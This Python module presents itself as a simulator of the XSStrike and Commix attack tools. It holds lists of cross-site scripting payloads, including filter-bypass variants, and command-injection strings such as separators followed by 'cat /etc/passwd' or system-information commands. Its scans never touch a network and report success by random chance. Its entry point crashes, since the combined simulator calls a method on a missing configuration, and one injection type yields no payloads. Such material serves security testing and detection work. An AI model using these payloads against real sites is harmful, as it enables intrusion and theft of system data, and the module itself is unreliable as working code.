"""
XSStrike and Commix Attack Simulator

This module simulates XSS (Cross-Site Scripting) and command injection attacks
using patterns and techniques similar to XSStrike and Commix tools.

XSStrike Simulation:
- DOM-based XSS detection
- Reflected XSS identification
- Stored XSS testing
- Context-aware payload generation
- WAF bypass techniques

Commix Simulation:
- Command injection detection
- Blind command injection
- Semi-blind command injection
- File-based command injection
- Time-based detection

Classes:
    XSSPayload: Data class for XSS attack payloads
    CommandInjectionPayload: Data class for command injection payloads
    XSStrikeSimulator: Simulates XSStrike functionality
    CommixSimulator: Simulates Commix functionality
    CombinedSimulator: Combined XSS and command injection simulator
"""

import random
import time
import re
import base64
import urllib.parse
from datetime import datetime, timedelta
from typing import List, Dict, Optional, Tuple, Set
from dataclasses import dataclass, field
from enum import Enum


class XSSContext(Enum):
    """Enumeration of XSS contexts for payload generation."""
    HTML = "html"
    ATTRIBUTE = "attribute"
    SCRIPT = "script"
    STYLE = "style"
    URL = "url"
    JSON = "json"


class CommandInjectionType(Enum):
    """Enumeration of command injection types."""
    BLIND = "blind"
    SEMI_BLIND = "semi_blind"
    DIRECT = "direct"
    TIME_BASED = "time_based"
    FILE_BASED = "file_based"


@dataclass
class XSSPayload:
    """
    Data class representing an XSS attack payload.
    
    Attributes:
        payload: The XSS payload string
        context: Context where the payload is intended to execute
        encoding: Encoding technique used (if any)
        waf_bypass: Whether this is a WAF bypass attempt
        dom_based: Whether this targets DOM-based XSS
        browser_specific: Target browser (if specific)
        success_probability: Estimated success probability (0-1)
        description: Human-readable description
    """
    payload: str
    context: XSSContext
    encoding: Optional[str] = None
    waf_bypass: bool = False
    dom_based: bool = False
    browser_specific: Optional[str] = None
    success_probability: float = 0.5
    description: str = ""


@dataclass
class CommandInjectionPayload:
    """
    Data class representing a command injection payload.
    
    Attributes:
        payload: The command injection string
        injection_type: Type of command injection
        operating_system: Target OS (windows, linux, unix)
        command: The actual command being executed
        separator: Command separator used (, ;, &, |, etc.)
        blind_technique: Technique for blind injection detection
        time_delay: Expected time delay for time-based attacks
        output_method: How command output is retrieved
        description: Human-readable description
    """
    payload: str
    injection_type: CommandInjectionType
    operating_system: str
    command: str
    separator: str
    blind_technique: Optional[str] = None
    time_delay: Optional[float] = None
    output_method: str = "direct"
    description: str = ""


class XSStrikeSimulator:
    """
    XSStrike Attack Simulator for generating XSS attack patterns.
    
    This class simulates the functionality of XSStrike, a tool for detecting
    and exploiting Cross-Site Scripting vulnerabilities.
    """
    
    def __init__(self, config: Optional[Dict] = None):
        """
        Initialize the XSStrike simulator.
        
        Args:
            config: Configuration dictionary
        """
        self.config = config or {}
        
        # Basic XSS payloads for different contexts
        self.html_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<iframe src=javascript:alert('XSS')>",
            "<details open ontoggle=alert('XSS')>",
            "<marquee onstart=alert('XSS')>",
        ]
        
        self.attribute_payloads = [
            "' onmouseover='alert(1)'",
            "\" onmouseover=\"alert(1)\"",
            "javascript:alert('XSS')",
            "' autofocus onfocus='alert(1)'",
            "' onclick='alert(1)'",
        ]
        
        self.script_payloads = [
            "';alert('XSS');//",
            "\";alert('XSS');//",
            "</script><script>alert('XSS')</script>",
            "'-alert('XSS')-'",
            "\"-alert('XSS')-\"",
        ]
        
        # WAF bypass techniques
        self.waf_bypasses = [
            # Case variations
            "<ScRiPt>alert('XSS')</ScRiPt>",
            # Encoding variations
            "&lt;script&gt;alert('XSS')&lt;/script&gt;",
            # Character substitution
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            # Fragmentation
            "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
            # Using different events
            "<body onload=alert('XSS')>",
            # Using eval
            "<script>eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))</script>",
        ]
        
        # DOM XSS payloads
        self.dom_payloads = [
            "#<script>alert('DOM XSS')</script>",
            "javascript:alert('DOM XSS')",
            "data:text/html,<script>alert('DOM XSS')</script>",
            "#';alert('DOM XSS');//",
        ]
        
        # Browser-specific payloads
        self.browser_specific = {
            'chrome': [
                "<script>alert('Chrome XSS')</script>",
                "<iframe srcdoc='<script>alert(&quot;Chrome&quot;)</script>'>",
            ],
            'firefox': [
                "<script>alert('Firefox XSS')</script>",
                "<input autofocus onfocus=alert('Firefox')>",
            ],
            'safari': [
                "<script>alert('Safari XSS')</script>",
                "<svg><script>alert('Safari')</script></svg>",
            ],
            'ie': [
                "<script>alert('IE XSS')</script>",
                "<img src=x onerror=alert('IE')>",
            ],
        }
    
    def generate_xss_payloads(self, target_urls: List[str], contexts: List[XSSContext] = None) -> List[XSSPayload]:
        """
        Generate XSS payloads for given target URLs and contexts.
        
        Args:
            target_urls: List of target URLs
            contexts: List of XSS contexts to target
            
        Returns:
            List of XSSPayload objects
        """
        if contexts is None:
            contexts = list(XSSContext)
        
        payloads = []
        
        for url in target_urls:
            for context in contexts:
                # Generate basic payloads for this context
                context_payloads = self._get_payloads_for_context(context)
                
                for payload_str in context_payloads:
                    payload = XSSPayload(
                        payload=payload_str,
                        context=context,
                        success_probability=random.uniform(0.3, 0.9),
                        description=f"{context.value.title()} XSS payload"
                    )
                    payloads.append(payload)
                
                # Generate WAF bypass payloads
                if random.random() < 0.3:  # 30% chance of WAF bypass
                    bypass_payload = random.choice(self.waf_bypasses)
                    payload = XSSPayload(
                        payload=bypass_payload,
                        context=context,
                        waf_bypass=True,
                        success_probability=random.uniform(0.1, 0.6),
                        description=f"WAF bypass {context.value} XSS payload"
                    )
                    payloads.append(payload)
                
                # Generate DOM-based payloads
                if context == XSSContext.URL and random.random() < 0.4:
                    dom_payload = random.choice(self.dom_payloads)
                    payload = XSSPayload(
                        payload=dom_payload,
                        context=context,
                        dom_based=True,
                        success_probability=random.uniform(0.2, 0.7),
                        description="DOM-based XSS payload"
                    )
                    payloads.append(payload)
        
        return payloads
    
    def simulate_xss_scan(self, target_url: str) -> Dict:
        """
        Simulate a comprehensive XSS scan of a target URL.
        
        Args:
            target_url: Target URL to scan
            
        Returns:
            Dictionary containing scan results
        """
        scan_start = datetime.now()
        scan_id = f"xsstrike_scan_{int(time.time())}"
        
        # Extract parameters from URL
        parameters = self._extract_parameters(target_url)
        
        # Generate payloads for testing
        all_contexts = list(XSSContext)
        payloads = self.generate_xss_payloads([target_url], all_contexts)
        
        # Simulate testing each parameter with various payloads
        vulnerabilities = []
        tested_payloads = 0
        
        for param in parameters:
            for payload in random.sample(payloads, min(20, len(payloads))):
                tested_payloads += 1
                
                # Simulate payload testing
                if self._simulate_payload_success(payload):
                    vulnerability = {
                        'parameter': param,
                        'payload': payload.payload,
                        'context': payload.context.value,
                        'type': 'reflected' if not payload.dom_based else 'dom',
                        'severity': self._determine_xss_severity(payload),
                        'waf_bypass': payload.waf_bypass,
                        'evidence': self._generate_xss_evidence(payload),
                    }
                    vulnerabilities.append(vulnerability)
        
        scan_duration = datetime.now() - scan_start
        
        scan_results = {
            'scan_id': scan_id,
            'target_url': target_url,
            'start_time': scan_start.isoformat(),
            'duration_seconds': scan_duration.total_seconds(),
            'parameters_tested': len(parameters),
            'payloads_tested': tested_payloads,
            'vulnerabilities_found': len(vulnerabilities),
            'vulnerabilities': vulnerabilities,
            'scan_statistics': {
                'contexts_tested': len(all_contexts),
                'waf_bypass_attempts': len([p for p in payloads if p.waf_bypass]),
                'dom_tests': len([p for p in payloads if p.dom_based]),
                'success_rate': len(vulnerabilities) / tested_payloads if tested_payloads > 0 else 0,
            }
        }
        
        return scan_results
    
    def _get_payloads_for_context(self, context: XSSContext) -> List[str]:
        """Get appropriate payloads for a specific context."""
        if context == XSSContext.HTML:
            return self.html_payloads
        elif context == XSSContext.ATTRIBUTE:
            return self.attribute_payloads
        elif context == XSSContext.SCRIPT:
            return self.script_payloads
        elif context == XSSContext.URL:
            return [urllib.parse.quote(p) for p in self.html_payloads]
        else:
            return self.html_payloads  # Default fallback
    
    def _extract_parameters(self, url: str) -> List[str]:
        """Extract parameter names from a URL."""
        try:
            from urllib.parse import urlparse, parse_qs
            parsed = urlparse(url)
            return list(parse_qs(parsed.query).keys())
        except Exception:
            return ['q', 'search', 'id', 'user', 'page']  # Default parameters
    
    def _simulate_payload_success(self, payload: XSSPayload) -> bool:
        """Simulate whether a payload would be successful."""
        return random.random() < payload.success_probability
    
    def _determine_xss_severity(self, payload: XSSPayload) -> str:
        """Determine the severity of an XSS vulnerability."""
        if payload.dom_based:
            return 'High'
        elif payload.waf_bypass:
            return 'Medium'
        elif payload.context in [XSSContext.SCRIPT, XSSContext.HTML]:
            return 'High'
        else:
            return 'Medium'
    
    def _generate_xss_evidence(self, payload: XSSPayload) -> str:
        """Generate evidence for XSS vulnerability."""
        return f"Payload '{payload.payload}' executed successfully in {payload.context.value} context"


class CommixSimulator:
    """
    Commix Attack Simulator for generating command injection patterns.
    
    This class simulates the functionality of Commix, a tool for detecting
    and exploiting command injection vulnerabilities.
    """
    
    def __init__(self, config: Optional[Dict] = None):
        """
        Initialize the Commix simulator.
        
        Args:
            config: Configuration dictionary
        """
        self.config = config or {}
        
        # Command injection separators
        self.separators = {
            'linux': [';', '&', '|', '&&', '||', '\n', '`', '$()'],
            'windows': [';', '&', '|', '&&', '||', '\n'],
            'unix': [';', '&', '|', '&&', '||', '\n', '`', '$()'],
        }
        
        # Basic commands for different OS
        self.commands = {
            'linux': {
                'info': ['id', 'whoami', 'uname -a', 'pwd', 'ls'],
                'files': ['cat /etc/passwd', 'ls -la', 'find / -name "*.conf"'],
                'network': ['ifconfig', 'netstat -an', 'ps aux'],
            },
            'windows': {
                'info': ['whoami', 'hostname', 'systeminfo', 'dir'],
                'files': ['type C:\\windows\\system32\\drivers\\etc\\hosts', 'dir C:\\'],
                'network': ['ipconfig', 'netstat -an', 'tasklist'],
            },
            'unix': {
                'info': ['id', 'whoami', 'uname -a', 'pwd'],
                'files': ['cat /etc/passwd', 'ls -la'],
                'network': ['ifconfig', 'netstat -an'],
            },
        }
        
        # Time-based detection commands
        self.time_commands = {
            'linux': ['sleep 5', 'ping -c 5 127.0.0.1'],
            'windows': ['timeout 5', 'ping -n 5 127.0.0.1'],
            'unix': ['sleep 5', 'ping -c 5 127.0.0.1'],
        }
        
        # File-based techniques
        self.file_techniques = {
            'linux': [
                'echo "command_output" > /tmp/output.txt',
                'whoami > /var/tmp/result.txt',
            ],
            'windows': [
                'echo "command_output" > C:\\temp\\output.txt',
                'whoami > C:\\temp\\result.txt',
            ],
        }
    
    def generate_command_injection_payloads(self, target_urls: List[str], 
                                          operating_systems: List[str] = None) -> List[CommandInjectionPayload]:
        """
        Generate command injection payloads for given targets.
        
        Args:
            target_urls: List of target URLs
            operating_systems: List of target OS types
            
        Returns:
            List of CommandInjectionPayload objects
        """
        if operating_systems is None:
            operating_systems = ['linux', 'windows', 'unix']
        
        payloads = []
        injection_types = list(CommandInjectionType)
        
        for url in target_urls:
            for os_type in operating_systems:
                for injection_type in injection_types:
                    # Generate payloads for this combination
                    type_payloads = self._generate_payloads_for_type(injection_type, os_type)
                    payloads.extend(type_payloads)
        
        return payloads
    
    def simulate_command_injection_scan(self, target_url: str) -> Dict:
        """
        Simulate a comprehensive command injection scan.
        
        Args:
            target_url: Target URL to scan
            
        Returns:
            Dictionary containing scan results
        """
        scan_start = datetime.now()
        scan_id = f"commix_scan_{int(time.time())}"
        
        # Extract parameters
        parameters = self._extract_parameters(target_url)
        
        # Generate payloads for all OS types
        payloads = self.generate_command_injection_payloads([target_url])
        
        # Simulate testing
        vulnerabilities = []
        tested_payloads = 0
        
        for param in parameters:
            for payload in random.sample(payloads, min(30, len(payloads))):
                tested_payloads += 1
                
                # Simulate payload testing
                if self._simulate_injection_success(payload):
                    vulnerability = {
                        'parameter': param,
                        'payload': payload.payload,
                        'injection_type': payload.injection_type.value,
                        'operating_system': payload.operating_system,
                        'command': payload.command,
                        'separator': payload.separator,
                        'severity': self._determine_injection_severity(payload),
                        'evidence': self._generate_injection_evidence(payload),
                    }
                    vulnerabilities.append(vulnerability)
        
        scan_duration = datetime.now() - scan_start
        
        scan_results = {
            'scan_id': scan_id,
            'target_url': target_url,
            'start_time': scan_start.isoformat(),
            'duration_seconds': scan_duration.total_seconds(),
            'parameters_tested': len(parameters),
            'payloads_tested': tested_payloads,
            'vulnerabilities_found': len(vulnerabilities),
            'vulnerabilities': vulnerabilities,
            'scan_statistics': {
                'injection_types_tested': len(list(CommandInjectionType)),
                'operating_systems_tested': ['linux', 'windows', 'unix'],
                'success_rate': len(vulnerabilities) / tested_payloads if tested_payloads > 0 else 0,
            }
        }
        
        return scan_results
    
    def _generate_payloads_for_type(self, injection_type: CommandInjectionType, 
                                  os_type: str) -> List[CommandInjectionPayload]:
        """Generate payloads for a specific injection type and OS."""
        payloads = []
        separators = self.separators.get(os_type, [';', '&'])
        
        if injection_type == CommandInjectionType.DIRECT:
            commands = self.commands.get(os_type, {}).get('info', ['whoami'])
            for sep in separators:
                for cmd in commands:
                    payload_str = f"valid_input{sep}{cmd}"
                    payload = CommandInjectionPayload(
                        payload=payload_str,
                        injection_type=injection_type,
                        operating_system=os_type,
                        command=cmd,
                        separator=sep,
                        description=f"Direct command injection using {sep} separator"
                    )
                    payloads.append(payload)
        
        elif injection_type == CommandInjectionType.BLIND:
            commands = self.commands.get(os_type, {}).get('files', ['ls'])
            for sep in separators:
                for cmd in commands:
                    payload_str = f"valid_input{sep}{cmd} > /dev/null"
                    payload = CommandInjectionPayload(
                        payload=payload_str,
                        injection_type=injection_type,
                        operating_system=os_type,
                        command=cmd,
                        separator=sep,
                        blind_technique="output_suppression",
                        description=f"Blind command injection with output suppression"
                    )
                    payloads.append(payload)
        
        elif injection_type == CommandInjectionType.TIME_BASED:
            time_cmds = self.time_commands.get(os_type, ['sleep 5'])
            for sep in separators:
                for cmd in time_cmds:
                    payload_str = f"valid_input{sep}{cmd}"
                    payload = CommandInjectionPayload(
                        payload=payload_str,
                        injection_type=injection_type,
                        operating_system=os_type,
                        command=cmd,
                        separator=sep,
                        time_delay=5.0,
                        description=f"Time-based command injection with {cmd}"
                    )
                    payloads.append(payload)
        
        elif injection_type == CommandInjectionType.FILE_BASED:
            file_cmds = self.file_techniques.get(os_type, [])
            for sep in separators:
                for cmd in file_cmds:
                    payload_str = f"valid_input{sep}{cmd}"
                    payload = CommandInjectionPayload(
                        payload=payload_str,
                        injection_type=injection_type,
                        operating_system=os_type,
                        command=cmd,
                        separator=sep,
                        output_method="file_write",
                        description=f"File-based command injection"
                    )
                    payloads.append(payload)
        
        return payloads
    
    def _extract_parameters(self, url: str) -> List[str]:
        """Extract parameter names from a URL."""
        try:
            from urllib.parse import urlparse, parse_qs
            parsed = urlparse(url)
            return list(parse_qs(parsed.query).keys())
        except Exception:
            return ['cmd', 'exec', 'system', 'file', 'path']  # Common command injection parameters
    
    def _simulate_injection_success(self, payload: CommandInjectionPayload) -> bool:
        """Simulate whether a command injection would be successful."""
        # Different injection types have different success rates
        success_rates = {
            CommandInjectionType.DIRECT: 0.4,
            CommandInjectionType.BLIND: 0.3,
            CommandInjectionType.TIME_BASED: 0.5,
            CommandInjectionType.FILE_BASED: 0.2,
            CommandInjectionType.SEMI_BLIND: 0.35,
        }
        
        base_rate = success_rates.get(payload.injection_type, 0.3)
        return random.random() < base_rate
    
    def _determine_injection_severity(self, payload: CommandInjectionPayload) -> str:
        """Determine the severity of a command injection vulnerability."""
        if payload.injection_type == CommandInjectionType.DIRECT:
            return 'Critical'
        elif payload.injection_type in [CommandInjectionType.TIME_BASED, CommandInjectionType.FILE_BASED]:
            return 'High'
        else:
            return 'Medium'
    
    def _generate_injection_evidence(self, payload: CommandInjectionPayload) -> str:
        """Generate evidence for command injection vulnerability."""
        if payload.injection_type == CommandInjectionType.TIME_BASED:
            return f"Response delay of {payload.time_delay} seconds detected"
        elif payload.injection_type == CommandInjectionType.FILE_BASED:
            return f"File creation confirmed at target location"
        else:
            return f"Command '{payload.command}' executed successfully"


class CombinedSimulator:
    """
    Combined XSS and Command Injection simulator.
    
    This class provides a unified interface for generating both XSS and
    command injection attack datasets using XSStrike and Commix simulators.
    """
    
    def __init__(self, config: Optional[Dict] = None):
        """
        Initialize the combined simulator.
        
        Args:
            config: Configuration dictionary
        """
        self.config = config or {}
        self.xss_simulator = XSStrikeSimulator(config.get('xsstrike', {}))
        self.commix_simulator = CommixSimulator(config.get('commix', {}))
    
    def generate_combined_dataset(self, target_urls: List[str], 
                                attack_types: List[str] = None) -> Dict:
        """
        Generate a combined dataset of XSS and command injection attacks.
        
        Args:
            target_urls: List of target URLs
            attack_types: List of attack types to include ('xss', 'command_injection')
            
        Returns:
            Dictionary containing combined attack dataset
        """
        if attack_types is None:
            attack_types = ['xss', 'command_injection']
        
        dataset = {
            'generation_time': datetime.now().isoformat(),
            'target_urls': target_urls,
            'attack_types': attack_types,
            'xss_attacks': [],
            'command_injection_attacks': [],
            'statistics': {},
        }
        
        if 'xss' in attack_types:
            xss_payloads = self.xss_simulator.generate_xss_payloads(target_urls)
            dataset['xss_attacks'] = [
                {
                    'payload': p.payload,
                    'context': p.context.value,
                    'encoding': p.encoding,
                    'waf_bypass': p.waf_bypass,
                    'dom_based': p.dom_based,
                    'success_probability': p.success_probability,
                    'description': p.description,
                }
                for p in xss_payloads
            ]
        
        if 'command_injection' in attack_types:
            cmd_payloads = self.commix_simulator.generate_command_injection_payloads(target_urls)
            dataset['command_injection_attacks'] = [
                {
                    'payload': p.payload,
                    'injection_type': p.injection_type.value,
                    'operating_system': p.operating_system,
                    'command': p.command,
                    'separator': p.separator,
                    'time_delay': p.time_delay,
                    'description': p.description,
                }
                for p in cmd_payloads
            ]
        
        # Calculate statistics
        dataset['statistics'] = {
            'total_xss_payloads': len(dataset['xss_attacks']),
            'total_command_injection_payloads': len(dataset['command_injection_attacks']),
            'total_payloads': len(dataset['xss_attacks']) + len(dataset['command_injection_attacks']),
            'xss_contexts': len(set(p['context'] for p in dataset['xss_attacks'])),
            'command_injection_types': len(set(p['injection_type'] for p in dataset['command_injection_attacks'])),
        }
        
        return dataset
    
    def run_comprehensive_scan(self, target_url: str) -> Dict:
        """
        Run a comprehensive scan combining XSS and command injection detection.
        
        Args:
            target_url: Target URL to scan
            
        Returns:
            Dictionary containing comprehensive scan results
        """
        scan_start = datetime.now()
        
        # Run both scans
        xss_results = self.xss_simulator.simulate_xss_scan(target_url)
        cmd_results = self.commix_simulator.simulate_command_injection_scan(target_url)
        
        scan_duration = datetime.now() - scan_start
        
        comprehensive_results = {
            'scan_id': f"combined_scan_{int(time.time())}",
            'target_url': target_url,
            'start_time': scan_start.isoformat(),
            'total_duration_seconds': scan_duration.total_seconds(),
            'xss_scan': xss_results,
            'command_injection_scan': cmd_results,
            'summary': {
                'total_vulnerabilities': (xss_results['vulnerabilities_found'] + 
                                        cmd_results['vulnerabilities_found']),
                'xss_vulnerabilities': xss_results['vulnerabilities_found'],
                'command_injection_vulnerabilities': cmd_results['vulnerabilities_found'],
                'critical_vulnerabilities': len([
                    v for v in cmd_results['vulnerabilities'] 
                    if v.get('severity') == 'Critical'
                ]),
                'high_vulnerabilities': len([
                    v for v in (xss_results['vulnerabilities'] + cmd_results['vulnerabilities'])
                    if v.get('severity') == 'High'
                ]),
            }
        }
        
        return comprehensive_results


def main():
    """
    Main function for running the combined simulator as a standalone script.
    """
    simulator = CombinedSimulator()
    
    # Example usage
    target_urls = [
        "http://testsite.com/search.php?q=test",
        "http://testsite.com/execute.php?cmd=whoami", 
        "http://testsite.com/comment.php?msg=hello",
    ]
    
    # Generate combined dataset
    dataset = simulator.generate_combined_dataset(target_urls)
    print(f"Generated dataset with {dataset['statistics']['total_payloads']} total payloads")
    print(f"XSS payloads: {dataset['statistics']['total_xss_payloads']}")
    print(f"Command injection payloads: {dataset['statistics']['total_command_injection_payloads']}")
    
    # Run comprehensive scan
    scan_results = simulator.run_comprehensive_scan(target_urls[0])
    print(f"\nComprehensive scan results:")
    print(f"Total vulnerabilities found: {scan_results['summary']['total_vulnerabilities']}")
    print(f"XSS vulnerabilities: {scan_results['summary']['xss_vulnerabilities']}")
    print(f"Command injection vulnerabilities: {scan_results['summary']['command_injection_vulnerabilities']}")


if __name__ == "__main__":
    main()
